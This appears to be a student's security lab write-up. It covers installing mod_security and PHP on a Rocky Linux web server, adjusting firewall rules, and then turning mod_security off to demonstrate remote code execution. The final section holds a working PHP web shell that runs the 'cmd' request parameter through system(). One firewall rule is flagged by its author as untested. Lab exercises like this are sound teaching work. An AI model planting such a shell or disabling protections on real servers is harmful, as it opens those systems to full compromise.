# Network Map
No change from week 3

# Introduction
This lab has us installing mod_security on web01

we are also going to be installing its core rules and php. Heres the command we used:

- `sudo dnf install mod_security mod_security_crs php php-common php-opcache php-cli php-gd php-curl php-mysqlnd -y`

# First roadblock
This should not work (if you have been following my configs directly) since in [Lab 4.2] we set up firewall rules that blocked all connections, isolating web01. To solve this we need to add a temporary firewall rule that allows connection to the internet like we did for our LAN to WAN connections. 

```bash
#allows connections to WAN
set firewall ipv4 name DMZ_to_WAN rule 2 action accept

set firewall ipv4 name WAN_to_DMZ rule 2 action accept

commit
```

Then run the command. Once we finish installing you can immediatly delete the rules you made with:

```bash
delete firewall ipv4 name DMZ_to_WAN rule 2

delete firewall ipv4 name WAN_to_DMZ rule 2

commit
save
```

Once the install is complete restart `httpd`

# Connecting to web01

So the next thing we are going to do is access our webpage through rw01. In some cases you may need to allow an ip to be accessed with raw headers.

It should be a command like this: 
- `SecRule REMOTE_ADDR "@ipMatch <IP address of webserver>" "phase:1,id:200000001,nolog,allow,ctl:ruleEngine=off"`
  - I didn't test this, so it may not be right.

# Using PHP to run remote code

So for this section of the lab we need to do the counter intuitive thing and disable mod_security. To do this navigate to `/etc/httpd/conf.d` and edit the file `mod_security.conf`. This is assuming apache on rocky linux 9.

command: `vi /etc/httpd/conf.d/mod_security.conf`

In this file locate the line:
- `SecRuleEngine On` 
and change it to:
- `SecRuleEngine Off`

to turn it back on, just change it back to `On`.

Then in your apache webpage directory `/var/www/html` I made a script with a vulnrability:

```php
<html>
  <body>
    <form method="GET" name="shell">
      <input type="TEXT" name="cmd" size="80">
      <input type="SUBMIT" value="Execute">
    </form> 
    <pre> 
      <?php if(isset($_GET['cmd'])) 
        { system($_GET['cmd']); } ?> 
    </pre> 
  </body>
</html>
```

accessing this page on rw01 and we see an execution box. To run commands you need to put the full command path (I.E. `/usr/sbin/ip a`).
This is a simple Remote code execution vulnerability. But some commands work without full path. Not sure which or why.

Past this re-enable mod_security



